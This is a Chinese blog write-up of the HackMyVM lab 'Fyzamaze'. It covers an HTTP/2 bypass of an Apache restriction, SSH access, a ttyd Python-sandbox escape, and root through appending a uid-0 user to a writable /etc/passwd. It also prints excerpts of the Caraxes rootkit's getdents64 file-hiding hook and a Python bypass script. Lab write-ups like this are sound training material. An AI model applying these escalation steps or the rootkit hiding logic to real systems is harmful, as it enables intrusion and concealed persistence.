+++
date = '2026-12-18T18:01:18+08:00'
draft = false
title = '[HMV]Fyzamaze渗透记录'
tags = ['渗透','HackMyVM','HTTP2','Rootkit']
categories = ["靶机渗透"]
+++

![](https://hackmyvm.eu/static/images/vm/fyzamaze.png)

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.38

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ sudo arp-scan -l
[sudo] kali 的密码：
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.38     00:0c:29:b7:8d:ba       VMware, Inc.
10.10.10.254    00:50:56:ed:44:c5       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.977 seconds (129.49 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:19 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00016s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https

Nmap done: 1 IP address (1 host up) scanned in 1.86 seconds
```

详细扫描, 发现80和443使用的是Werkzeug服务器, 是运行在python上的简易服务器, 通常用于本地开发和调试

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn -sT -sV -sC -O -p22,80,443,1 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:19 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00038s latency).

PORT    STATE  SERVICE  VERSION
1/tcp   closed tcpmux
22/tcp  open   ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp  open   http     Werkzeug httpd 3.1.9 (Python 3.13.5)
|_http-server-header: Werkzeug/3.1.9 Python/3.13.5
|_http-title: AmazeCTF - Home
443/tcp open   ssl/http Werkzeug httpd 3.1.9 (Python 3.13.5)
|_http-title: AmazeCTF - Home
| tls-alpn:
|   http/1.1
|_  h2
| ssl-cert: Subject: commonName=192.168.124.132/organizationName=AmazeCTF/stateOrProvinceName=State/countryName=US
| Not valid before: 2026-10-24T09:39:28
|_Not valid after:  2027-10-24T09:39:28
|_http-server-header: Werkzeug/3.1.9 Python/3.13.5
|_ssl-date: TLS randomness does not represent time
MAC Address: 00:0C:29:B7:8D:BA (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/18%OT=22%CT=1%CU=41279%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B2508D9%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10D%TI=Z%CI=Z%TS
OS:=21)SEQ(SP=104%GCD=1%ISR=10B%TI=Z%CI=Z%TS=21)SEQ(SP=105%GCD=1%ISR=10A%TI
OS:=Z%CI=Z%TS=21)SEQ(SP=FE%GCD=1%ISR=106%TI=Z%CI=Z%II=I%TS=21)SEQ(SP=FF%GCD
OS:=1%ISR=10E%TI=Z%CI=Z%TS=21)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT1
OS:1NW7%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE
OS:88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=
OS:)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W
OS:=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%R
OS:D=B1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%
OS:DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%U
OS:N=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.84 seconds
```

漏洞扫描, 没有收获

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ nmap -Pn --script=vuln -p22,80,443 10.10.10.38
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 18:21 +0800
Nmap scan report for 10.10.10.38
Host is up (0.00041s latency).

PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-fileupload-exploiter: 
|   
|_    Couldn't find a file-type field.
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
443/tcp open  https
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-fileupload-exploiter: 
|   
|_    Couldn't find a file-type field.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
MAC Address: 00:0C:29:B7:8D:BA (VMware)

Nmap done: 1 IP address (1 host up) scanned in 32.72 seconds
```

## Web渗透

访问80端口

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/80%E7%AB%AF%E5%8F%A3.avif)

进入login面板, 尝试了常见的sql注入和弱口令, 没有成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/login%E9%9D%A2%E6%9D%BF.avif)

目录爆破

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ gobuster dir -u http://10.10.10.38/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,zip,sql,bak,gz,html.htm -t 25
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.10.38/
[+] Method:                  GET
[+] Threads:                 25
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              html.htm,txt,zip,sql,bak,gz
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
login                (Status: 200) [Size: 2999]
admin                (Status: 403) [Size: 316]
server-status        (Status: 403) [Size: 316]
Progress: 1543906 / 1543906 (100.00%)
===============================================================
Finished
===============================================================
```

访问/admin, 却返回了Apache的403页面, 说明该网站有可能使用Apache作为反向代理, PythonWeb后端, 并且这个请求是被Apache拦截的

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/Apache403.avif)

测试发现Apache对/admin的访问仅对HTTP/1.1有效, 可以使用HTTP2进行访问  
注意需要使用`--http2-prior-knowledge`跳过协商, 不然服务器会退回到HTTP/1.1

```shell
curl --http2-prior-knowledge  https://10.10.10.38/admin -k -s
```

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>CTF Operation Report - Admin Dashboard</title>
    <style>
        body { font-family: 'Courier New', Courier, monospace; background-color: #1e1e1e; color: #d4d4d4; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; }
        .report-box { background: #252526; padding: 40px; border-radius: 6px; box-shadow: 0 4px 15px rgba(0,0,0,0.5); width: 650px; border: 1px solid #3c3c3c; }
        h1 { color: #4ec9b0; text-align: center; font-size: 20px; margin-bottom: 20px; border-bottom: 1px solid #3c3c3c; padding-bottom: 10px; }
        .section { margin-bottom: 20px; }
        .section-title { font-weight: bold; color: #569cd6; margin-bottom: 5px; font-size: 13px; text-transform: uppercase; letter-spacing: 1px; }
        .code-block { background: #1e1e1e; padding: 10px; border-radius: 4px; border: 1px solid #333; font-size: 13px; color: #ce9178; line-height: 1.4; }
        .credentials { background: #2d2d2d; border-left: 4px solid #4ec9b0; padding: 15px; margin-top: 20px; font-size: 14px; }
        .credentials span { color: #dcdcaa; font-weight: bold; }
    </style>
</head>
<body>
    <div class="report-box">
        <h1>[SECURITY ASSESSMENT REPORT] H2.CL DESYNC</h1>

        <div class="section">
            <div class="section-title">1. Target Architecture Overview</div>
            <div class="code-block">
                Target Hostname: AMAZE-NIX02<br>
                Frontend Proxy: Apache (HTTP/2 h2/h2c support)<br>
                Backend Server: Python Werkzeug (HTTP/1.1)
            </div>
        </div>

        <div class="section">
            <div class="section-title">2. Exploitation Execution Summary</div>
            <div class="code-block">
                Vulnerability Class: HTTP/2 Request Smuggling (H2.CL)<br>
                Access Method: Bypassed /admin Proxy Restriction via Desync Payload<br>
                Execution State: Smuggled internal request successfully processed by backend.
            </div>
        </div>

        <div class="section">
            <div class="section-title">3. Retrieved Privileged Credentials</div>
            <div class="credentials">
                Username: <span>peeker</span><br>
                Password: <span>PeakPeeking#cherrypickin'</span>
            </div>
        </div>
    </div>
</body>
</html>
```

得到用户名`peeker`, 密码`PeakPeeking#cherrypickin'`, 注意密码末尾有一个单引号

使用该凭据登录/login, 然而还是无法登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/%E6%97%A0%E6%B3%95%E7%99%BB%E5%BD%95.avif)

那会不会是SSH的凭据?

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ ssh peeker@10.10.10.38       
The authenticity of host '10.10.10.38 (10.10.10.38)' can't be established.
ED25519 key fingerprint is: SHA256:8Kv1pIelObhOExGJES8y5Q5bwffWAThono2BuWMfxys
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.10.10.38' (ED25519) to the list of known hosts.
peeker@10.10.10.38's password: 
Linux amaze 6.12.113+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.113-1 (2026-10-15) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Dec  8 13:34:16 2026 from 192.168.1.16
peeker@amaze:~$ ls
user.txt
peeker@amaze:~$ cat user.txt 
USER{4f168412ed33725ac2d882ba02f8811e8247e4e7974026994cfa2ec97dd2972d}
```

登录成功, 获得UserFlag

## 权限提升

### passwd提权

查看passwd, 发现它属主和属组居然是www-data

```shell
peeker@amaze:~$ ls -lh /etc/passwd /etc/shadow
-rw-r--r-- 1 www-data www-data 1.3K Oct 24 11:41 /etc/passwd
-rw-r----- 1 root     shadow    823 Dec  8 13:22 /etc/shadow
```

查看所有用户为www-data的进程

```shell
peeker@amaze:~$ ps aux | grep www-data
www-data    1117  0.0  0.0   1568  1100 ?        Ss   05:17   0:00 /usr/local/bin/ttyd -W -i 127.0.0.1 -p 7681 -t theme {background:#1e1e1e} /var/opt/hardening
www-data    1406  1.1  0.8 1431256 17056 ?       Sl   05:32   1:03 /usr/sbin/apache2 -k start
www-data    1407  1.3  0.8 1431152 16544 ?       Sl   05:32   1:11 /usr/sbin/apache2 -k start
peeker      1891  0.0  0.1   6520  2292 pts/0    S+   07:04   0:00 grep www-data
```

注意到ttyd在本地7681端口上开放了服务, 且启动的是/var/opt/hardening, 不是默认的BASH

> ttyd 是一个命令行工具，用于通过网页共享终端。它能在浏览器中提供一个完整的终端界面，让你远程访问或共享命令行会话

使用SSH隧道穿透内网服务

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ ssh -L 8080:127.0.0.1:7681 peeker@10.10.10.38
```

攻击机访问`http://127.0.0.1:8080/`即可看到终端界面, 注意到标题提示这是一个Python沙盒环境

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Fyzamaze/ttyd.avif)

尝试启动一个bash, 成功, 且为www-data用户

```python
>>> import os
>>> os.system("/bin/bash")
www-data@amaze:/var/opt$
```

生成密码哈希

```shell
┌──(kali㉿kali)-[~/Fyzamaze]
└─$ openssl passwd pieyue     
$1$paYUbNij$2FC6TEz/4fEaxauXBi74r.
```

追加写入passwd文件

```shell
www-data@amaze:/var/opt$ cp /etc/passwd /tmp    # 先备份
www-data@amaze:/var/opt$ echo 'pieyue:$1$paYUbNij$2FC6TEz/4fEaxauXBi74r.:0:0:pieyue:/root:/bin/bash' >> /etc/passwd
```

现在切换到pieyue用户即可获得root权限, 密码与用户名一致

```shell
peeker@amaze:/var/opt$ su pieyue
Password: 
root@amaze:/var/opt# whoami
root
root@amaze:/var/opt# id
uid=0(root) gid=0(root) groups=0(root)
```

查看rootflag

```shell
root@amaze:/var/opt# cd /root; ls -a
.  ..  .bash_history  .bashrc  .local  .profile  root.txt  .ssh
root@amaze:~# cat root.txt 
No sh!t Otchumyelov, root isn't here. go screw yourself
- RSK
```

这是个假的flag, 我们继续找  
进入/var/www/html中, 发现rant.txt.bak

```shell
root@amaze:/var/www/html# ls -lah
total 620K
drwx------ 2 www-data www-data 4.0K Oct 24 12:10 .
drwxr-xr-x 3 root     root     4.0K Oct 23 10:29 ..
-rw-r--r-- 1 root     root      11K Oct 23 10:29 index.html
-rw-rw-r-- 1 root     root      155 Oct 24 12:10 rant.txt.bak
-rwxr-xr-x 1 root     root     594K Oct 24 11:22 rsync
```

```text
So you've found it, you happy with yourself?
You nosy little f-

I told you not to look.
You're scarred, I told you wouldn't get far.

GET OUT OF MY HOUSE
```

这里也没有flag  

### RootKit绕过

查看/mnt目录, 发现目录为空, 而硬链接数量却为3, 这说明该目录中理论上应该还存在一个目录, 但我们现在看不到

```shell
root@amaze:/mnt# ls -laih
total 8.0K
522241 drwxr-xr-x  3 root root 4.0K Oct 24 21:01 .
     2 drwxr-xr-x 18 root root 4.0K Dec  8 13:21 ..
```

查看系统运行的服务, 发现可疑服务`caraxes`

```shell
root@amaze:/mnt# ls -la /etc/systemd/system
total 92
drwxr-xr-x 19 root root 4096 Oct 24 22:19 .
drwxr-xr-x  5 root root 4096 Oct 23 09:44 ..
-rw-rw-r--  1 root root  223 Oct 24 02:41 caraxes.service
-rw-rw-r--  1 root root  215 Oct 24 21:01 caraxes-watchdog.service
lrwxrwxrwx  1 root root   46 Oct 24 08:01 dbus-fi.w1.wpa_supplicant1.service -> /usr/lib/systemd/system/wpa_supplicant.service
lrwxrwxrwx  1 root root   44 Oct 24 08:03 dbus-org.freedesktop.ModemManager1.service -> /usr/lib/systemd/system/ModemManager.service
lrwxrwxrwx  1 root root   57 Oct 24 08:01 dbus-org.freedesktop.nm-dispatcher.service -> /usr/lib/systemd/system/NetworkManager-dispatcher.service
lrwxrwxrwx  1 root root   49 Oct 23 09:44 dbus-org.freedesktop.timesync1.service -> /usr/lib/systemd/system/systemd-timesyncd.service
drwxr-xr-x  2 root root 4096 Oct 23 09:44 default.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:39 getty.target.wants
drwxr-xr-x  2 root root 4096 Oct 24 08:01 graphical.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 hibernate.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 hybrid-sleep.target.wants
lrwxrwxrwx  1 root root    9 Oct 24 08:21 ModemManager -> /dev/null
drwxr-xr-x  2 root root 4096 Oct 24 22:18 multi-user.target.wants
drwxr-xr-x  2 root root 4096 Oct 24 08:01 network-online.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:46 open-vm-tools.service.requires
drwxr-xr-x  2 root root 4096 Oct 24 08:03 sockets.target.wants
lrwxrwxrwx  1 root root   35 Oct 23 09:44 sshd.service -> /usr/lib/systemd/system/ssh.service
drwxr-xr-x  2 root root 4096 Oct 23 09:44 sshd.service.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 sshd@.service.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 ssh.service.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 ssh.socket.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 suspend.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 suspend-then-hibernate.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 09:44 sysinit.target.wants
drwxr-xr-x  2 root root 4096 Oct 23 10:00 timers.target.wants
-rw-rw-r--  1 root root  311 Oct 24 11:00 ttyd-sandbox.service
lrwxrwxrwx  1 root root   45 Oct 23 09:46 vmtoolsd.service -> /usr/lib/systemd/system/open-vm-tools.service
-rw-rw-r--  1 root root  279 Oct 24 03:06 werkzeug-backend.service
```

查看它, ExecStart=/sbin/insmod /mnt/caraxes/caraxes.ko代表系统在启动时会加载caraxes.ko这个模块到系统内核, 但刚刚我们并没有看到它

```shell
root@amaze:/mnt# cat /etc/systemd/system/caraxes.service 
[Unit]
Description=Load Caraxes rootkit module
After=local-fs.target
Before=multi-user.target

[Service]
Type=oneshot
ExecStart=/sbin/insmod /mnt/caraxes/caraxes.ko
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target
```

进入caraxes目录并列出内容

```shell
root@amaze:/mnt# cd caraxes
root@amaze:/mnt/caraxes# ls -lah
total 196K
drwxrwxr-x 3 root root 4.0K Oct 24 00:10 .
drwxr-xr-x 3 root root 4.0K Oct 24 21:01 ..
-rw-rw-r-- 1 root root 5.8K Oct 23 23:53 ftrace_helper.h
drwxrwxr-x 8 root root 4.0K Oct 23 23:53 .git
-rw-rw-r-- 1 root root  448 Oct 23 23:53 .gitignore
-rw-rw-r-- 1 root root 3.0K Oct 23 23:53 hooks_filldir.h
-rw-rw-r-- 1 root root 3.1K Oct 23 23:53 hooks_getdents64.h
-rw-rw-r-- 1 root root  560 Oct 23 23:53 hooks.h
-rw-rw-r-- 1 root root  35K Oct 23 23:53 LICENSE
-rw-rw-r-- 1 root root  184 Oct 23 23:53 Makefile
-rw-rw-r-- 1 root root  13K Oct 24 00:10 .module-common.o
-rw-rw-r-- 1 root root  70K Oct 24 00:10 ..module-common.o.cmd
-rw-rw-r-- 1 root root   23 Oct 24 00:10 modules.order
-rw-rw-r-- 1 root root  106 Oct 24 00:10 .modules.order.cmd
-rw-rw-r-- 1 root root    0 Oct 24 00:10 Module.symvers
-rw-rw-r-- 1 root root  156 Oct 24 00:10 .Module.symvers.cmd
-rw-rw-r-- 1 root root 6.2K Oct 23 23:53 README.md
-rw-rw-r-- 1 root root 1.5K Oct 24 00:08 rootkit.h
-rw-rw-r-- 1 root root 5.1K Oct 23 23:53 stdlib.h
```

查看hooks.h

```h
#pragma once

#include "ftrace_helper.h"

#include "hooks_getdents64.h"
//#include "hooks_filldir.h"

static struct ftrace_hook syscall_hooks[] = {
        HOOK("sys_getdents64", hook_sys_getdents64, &orig_sys_getdents64),
        //HOOK_NOSYS("fillonedir", hook_fillonedir, &orig_fillonedir),
        //HOOK_NOSYS("filldir", hook_filldir, &orig_filldir),
        //HOOK_NOSYS("filldir64", hook_filldir64, &orig_filldir64),
        //HOOK_NOSYS("compat_fillonedir", hook_compat_fillonedir, &orig_compat_fillonedir),
        //HOOK_NOSYS("compat_filldir", hook_compat_filldir, &orig_compat_filldir),
};
```

根据结构体名`ftrace_hook`可知该hook使用了`ftrace`来跟踪或拦截内核函数  
`sys_getdents64`: 要拦截的函数名, `getdents64` 是读取目录项的系统调用，用户态 ls、readdir 等最终会走到它。rootkit 通过 hook 它来过滤目录项，从而隐藏文件。  
`hook_sys_getdents64`：自定义的替换函数。当内核调用 sys_getdents64 时，实际会跳到这个函数

查看hooks_getdent64.h, 找到`hook_sys_getdents64`的函数定义:

```h
static asmlinkage int hook_sys_getdents64(unsigned int fd, struct linux_dirent __user *dirent, unsigned int count) {
        int res;

        res = orig_sys_getdents64(regs);


        if (res <= 0){
                // The original getdents failed - we aint mangling with that.
                return res;
        }

        res = evil(dirent, res, fd);

        return res;
}
```

发现它将原始的getdents64的结果用`evil`函数处理了, 向上翻可找到`evil`函数的定义:

```h
int __always_inline evil(struct linux_dirent __user * dirent, int res, int fd) {
        int err;
        unsigned long off = 0;
        struct kstat *stat = kzalloc(sizeof(struct kstat), GFP_KERNEL);
        int user;
        int group;
        struct linux_dirent64 *dir, *kdir, *kdirent, *prev = NULL;

        kdirent = kzalloc(res, GFP_KERNEL);
        if (kdirent == NULL){
                //printk(KERN_DEBUG "kzalloc failed\n");
                return res;
        }

        err = copy_from_user(kdirent, dirent, res);
        if (err){
                //printk(KERN_DEBUG "can not copy from user!\n");
                goto out;
        }

        int (*vfs_fstatat_ptr)(int, const char __user *, struct kstat *, int) = (int (*)(int, const char __user *, struct kstat *, int))lookup_name("vfs_fstatat");

        //printk(KERN_DEBUG "vfs_fstatat_ptr is at %lx\n", vfs_fstatat_ptr);

        while (off < res) {
                kdir = (void *)kdirent + off;
                dir = (void *)dirent + off;
                err = vfs_fstatat_ptr(fd, dir->d_name, stat, 0);
                if (err){
                        //printk(KERN_DEBUG "can not read file attributes!\n");
                        goto out;
                }
                user = (int)stat->uid.val;
                group = (int)stat->gid.val;
                if (strstr(kdir->d_name, MAGIC_WORD)
                        || user == USER_HIDE
                        || group == GROUP_HIDE) {
                        if (kdir == kdirent) {
                                res -= kdir->d_reclen;
                                memmove(kdir, (void *)kdir + kdir->d_reclen, res);
                                continue;
                        }
                        prev->d_reclen += kdir->d_reclen;
                } else {
                        prev = kdir;
                }
                off += kdir->d_reclen;
        }
        err = copy_to_user(dirent, kdirent, res);
        if (err){
                //printk(KERN_DEBUG "can not copy back to user!\n");
                goto out;
        }
        out:
                kfree(stat);
                kfree(kdirent);
        return res;
}
```

注意到隐藏条件

```h
if (strstr(kdir->d_name, MAGIC_WORD)
                        || user == USER_HIDE
                        || group == GROUP_HIDE) {
                            .............
                }
```

只要满足以下任意一个条件，文件或目录就会被隐藏：

1. 名称包含指定的关键词。
2. 文件属主 UID 是指定值。
3. 文件属组 GID 是指定值。

查看rootkit.h

```h
char* MAGIC_WORD = "caraxes";            
int USER_HIDE = 1001; // second user on a system                                   
int GROUP_HIDE = 21; // group: fax
```

现在我们知道这个rootkit会隐藏符合任意以下条件的文件

1. 文件名包含caraxes
2. 文件属组UID为1001
3. 文件属组GID为21

由于只hook了`getdents64`, 而没有hook旧版的`getdents`, 所以我们可以用旧函数来绕过  
使用python编写绕过脚本, 这里参考了[这篇WriteUp](https://sp1ke-sec.github.io/p/hmv-fyzamaze)

```python
#!/usr/bin/python3
import os, stat, sys, ctypes, struct

libc = ctypes.CDLL(None, use_errno=True)    # ctypes.CDLL(None) 加载当前进程的 libc，用于直接调用
SYS_getdents = 78

def listdir(path):
    # 只读+目录方式打开目录
    # O_RDONLY限制只读, O_DIRECTORY限制目标必须是目录, |按位或, 将两个标志合并
    fd = os.open(path, os.O_RDONLY | os.O_DIRECTORY)
    names = []
    try:
        size = 65536
        buf = ctypes.create_string_buffer(size) # 创建一个64kb的字符缓冲区
        while True:
            n = libc.syscall(
                ctypes.c_long(SYS_getdents),    # 系统调用号
                ctypes.c_int(fd),               # 目录文件描述符
                ctypes.byref(buf),              # byref取缓冲区指针
                ctypes.c_int(size)              # 缓冲区大小
                )                       # 返回实际写入的字节数, c_long类型
            n = ctypes.c_long(n).value  # 将c_long类型数据转换回python的int
            if n <= 0:
                break
            data = buf.raw[:n]  # 只取前 n 字节，也就是内核实际写入的目录项数据
            off = 0
            while off + 18 <= n:
                # < 小端序
                # Q: 无符号64位整数, 对应d_info(inode号)和d_off(目录项偏移)
                # H: 无符号16位整数, 对应d_reclen(记录长度, 这个目录项在缓冲区中占用的总字节数)
                d_ino, d_off, d_reclen = struct.unpack_from("<QQH", data, off)
                if d_reclen < 18 or off + d_reclen > n:
                    break
                # d_name在d_reclen之后, \x00结束
                nm = data[off+18: off + d_reclen].split(b"\x00", 1)[0]
                try:
                    nm = nm.decode("utf-8", "surrogateescape")  # surrogateescape 容忍非 UTF-8 字节
                except Exception:
                    nm = repr(nm)
                if nm not in (".", ".."):
                    names.append(nm)
                off += d_reclen
    finally:
        os.close(fd)
    return names

if __name__ == "__main__":
    path = sys.argv[1]
    names = listdir(path)
    for name in names:
        full = os.path.join(path, name)
        st = os.lstat(full)
        kind = 'd' if stat.S_ISDIR(st.st_mode) else ('l' if stat.S_ISLNK(st.st_mode) else 'f')
        print(f"{kind} {st.st_uid}:{st.st_gid} {st.st_size:>8} {full}", flush=True)
```

运行后发现root_caraxes.txt

```shell
root@amaze:/tmp# python3 getdents.py /mnt
f 0:0       71 /mnt/root_caraxes.txt
d 0:0     4096 /mnt/caraxes
```

读取获得rootflag

```text
ROOT{b915889cdd3a0d6dc360b0df2540ee83a5a500008f7fab2d6825ad60e5362440}
```
